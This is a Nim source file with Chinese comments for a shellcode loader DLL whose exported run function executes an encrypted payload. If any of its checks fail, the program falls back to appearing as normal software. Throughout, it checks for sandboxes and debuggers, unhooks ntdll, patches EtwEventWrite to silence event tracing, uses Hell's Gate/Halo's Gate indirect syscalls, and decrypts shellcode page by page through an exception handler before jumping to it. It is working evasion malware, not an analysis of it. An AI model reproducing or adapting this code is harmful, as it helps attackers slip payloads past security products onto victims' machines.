# ══════════════════════════════════════════════════════════════════════════
#  payload_dll.nim —— 导出一枚 `run(path) -> bool`
#
#  调用顺序（严格按需求，任一环不过就 return false，由 exe 转入正常软件功能）：
#   ① 出网检测（断网 = 云沙箱/隔离机 → false）
#   ② shellcode 文件存在性
#   ③ 反调试 / 反沙箱
#   ④ ntdll 脱钩（磁盘副本覆盖 .text，顺带把 ETW 打哑）
#   ⑤ 解析 SSN：地狱之门 → 被 hook 则光环之门
#   ⑥ 间接 syscall 建跳板（syscall 指令落在 ntdll，不在我们的内存里）
#   ⑦ 读密文 → NtAllocateVirtualMemory(RW) → 全部改 NOACCESS
#   ⑧ initGuard：VEH + 100ms 定时器
#   ⑨ 直接 call 入口：缺页由 VEH 现场解密单页
# ══════════════════════════════════════════════════════════════════════════
import winim/lean
import ./common, ./antienv, ./memguard

const
  MEM_COMMIT_RESERVE = 0x3000'u64
  MEM_RELEASE_C      = 0x8000'u32

# ── 读整个文件到 VirtualAlloc 出来的缓冲 ────────────────────────────────
proc readAll(path: cstring): tuple[data: pointer, size: uint] =
  let h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, nil,
                      OPEN_EXISTING, 0, 0)
  if h == INVALID_HANDLE_VALUE: return (nil, 0)
  defer: discard CloseHandle(h)
  let sz = GetFileSize(h, nil)
  if uint32(sz) == 0 or uint32(sz) == 0xFFFF_FFFF'u32: return (nil, 0)
  let buf = VirtualAlloc(nil, SIZE_T(uint32(sz)), DWORD(MEM_COMMIT_RESERVE), DWORD(PAGE_RW))
  if buf == nil: return (nil, 0)
  var got: DWORD = 0
  if ReadFile(h, buf, sz, addr got, nil) == 0 or got != sz:
    discard VirtualFree(buf, 0, DWORD(MEM_RELEASE_C))
    return (nil, 0)
  (buf, uint(sz))

# ── ntdll 脱钩：用磁盘副本覆盖内存里 ntdll 的 .text ──────────────────────
proc textSection(base: pointer): tuple[rva, vsize: uint] =
  let e = uint(u32At(base, 0x3C))
  let nsec = int(u16At(base, e + 6))
  let optS = int(u16At(base, e + 20))
  let sec0 = e + 24 + uint(optS)
  var i = 0
  while i < nsec:
    let s = pAdd(base, sec0 + uint(i) * 40)
    if bAt(s,0)=='.'.byte and bAt(s,1)=='t'.byte and bAt(s,2)=='e'.byte and
       bAt(s,3)=='x'.byte and bAt(s,4)=='t'.byte:
      return (uint(u32At(s, 12)), uint(u32At(s, 8)))
    inc i
  (0'u, 0'u)

proc unhookNtdll*(nt: pointer, protStub: pointer): bool =
  var disk = "C:\\Windows\\System32\\ntdll.dll".cstring
  let (dbuf, dsz) = readAll(disk)
  if dbuf == nil: return false
  defer: discard VirtualFree(dbuf, 0, DWORD(MEM_RELEASE_C))
  let (dRva, dVsz) = textSection(dbuf)
  let (mRva, mVsz) = textSection(nt)
  if dRva == 0 or mRva == 0: return false
  let span = min(dVsz, mVsz)
  if span == 0: return false
  # 内存里的 ntdll .text 改成 RW → 覆盖 → 改回 RX
  var p = pAdd(nt, mRva)
  var sz: uint = span
  var old: uint32
  if call6(protStub, CURRENT_PROC, cast[uint64](addr p), cast[uint64](addr sz),
           uint64(PAGE_RW), cast[uint64](addr old), 0'u64) != 0:
    return false
  copyMem(pAdd(nt, mRva), pAdd(dbuf, dRva), span)
  var p2 = pAdd(nt, mRva)
  var sz2: uint = span
  discard call6(protStub, CURRENT_PROC, cast[uint64](addr p2), cast[uint64](addr sz2),
                uint64(PAGE_RX), cast[uint64](addr old), 0'u64)
  true

# ── ETW 脱钩：把 EtwEventWrite 首字节改成 C3(ret) ───────────────────────
proc patchEtw*(nt: pointer, protStub: pointer): bool =
  let p = getProc(nt, "EtwEventWrite")
  if p == nil: return false
  var page = cast[pointer](cast[uint](p) and not 0xFFF'u)
  var sz: uint = PAGE_BYTES
  var old: uint32
  if call6(protStub, CURRENT_PROC, cast[uint64](addr page), cast[uint64](addr sz),
           uint64(PAGE_RW), cast[uint64](addr old), 0'u64) != 0:
    return false
  cast[ptr UncheckedArray[byte]](p)[0] = 0xC3'u8      # ret
  discard call6(protStub, CURRENT_PROC, cast[uint64](addr page), cast[uint64](addr sz),
                uint64(PAGE_RX), cast[uint64](addr old), 0'u64)
  true

# ── 导出入口 ─────────────────────────────────────────────────────────────
proc run*(path: cstring): bool {.stdcall, exportc: "run", dynlib.} =
  ## 返回 false 的每一种情况，exe 那边都会转入"正常软件功能"
  # ① 出网检测：断网直接 false（云沙箱绝大多数断网）
  if not isOnline(): return false

  # ② 文件存在性
  if path == nil or path[0] == '\0': return false
  if uint32(GetFileAttributesA(path)) == 0xFFFF_FFFF'u32: return false

  # ③ 反调试 + 反沙箱
  if not envOk(): return false

  # ④ 取 ntdll / 解析 SSN / 建间接 syscall 跳板
  let nt = findModule("ntdll.dll")
  if nt == nil: return false
  let ssnProt  = resolveSSN(nt, "NtProtectVirtualMemory")
  let ssnAlloc = resolveSSN(nt, "NtAllocateVirtualMemory")
  if ssnProt == HOOKED_SSN or ssnAlloc == HOOKED_SSN: return false
  let gadget = findSyscallGadget(nt)
  if gadget == nil: return false
  # 跳板内存：两块各一页（Protect 跳板 + Alloc 跳板），建好后整块 RX
  let stubMem = VirtualAlloc(nil, SIZE_T(PAGE_BYTES * 2), DWORD(MEM_COMMIT_RESERVE), DWORD(PAGE_RW))
  if stubMem == nil: return false
  let stubProt  = buildIndirectStub(ssnProt,  gadget, stubMem)
  let stubAlloc = buildIndirectStub(ssnAlloc, gadget, pAdd(stubMem, PAGE_BYTES))
  # 此时两页都是 RW，不能执行 —— 先用 kernel32 的 VirtualProtect 翻成 RX，
  # 之后所有改权限才走 stubProt（间接 syscall）。
  var spOldK: DWORD
  if VirtualProtect(stubMem, SIZE_T(PAGE_BYTES * 2), DWORD(PAGE_RX), addr spOldK) == 0:
    return false

  # ⑤ ntdll 脱钩 + ETW 打哑（顺序不能反：先让 ntdll 干净，再打 ETW）
  discard unhookNtdll(nt, stubProt)
  discard patchEtw(nt, stubProt)

  # ⑥ 读密文
  let (enc, encSize) = readAll(path)
  if enc == nil or encSize == 0: return false
  defer: discard VirtualFree(enc, 0, DWORD(MEM_RELEASE_C))
  if encSize div PAGE_BYTES > uint(MAX_PAGES): return false

  # ⑦ 申请载荷区（RW）→ 拷密文 → 整块 NOACCESS
  var base: pointer = nil
  var want: uint = encSize
  if call6(stubAlloc, CURRENT_PROC, cast[uint64](addr base), 0'u64,
           cast[uint64](addr want), uint64(MEM_COMMIT_RESERVE),
           uint64(PAGE_RW)) != 0: return false
  if base == nil: return false
  copyMem(base, enc, encSize)
  var page = base
  var span: uint = (encSize + PAGE_BYTES - 1) and not (PAGE_BYTES - 1)
  var noOld: uint32
  if call6(stubProt, CURRENT_PROC, cast[uint64](addr page), cast[uint64](addr span),
           uint64(PAGE_NA), cast[uint64](addr noOld), 0'u64) != 0: return false

  # ⑧ VEH + 100ms 定时器（此后该区默认全密文/NOACCESS）
  if not initGuard(base, encSize, stubProt, gXorKey): return false

  # ⑨ 直接调用入口：第一条指令就缺页，VEH 现场解密第一页后继续
  let entry = base
  cast[proc() {.stdcall.}](entry)()
  true
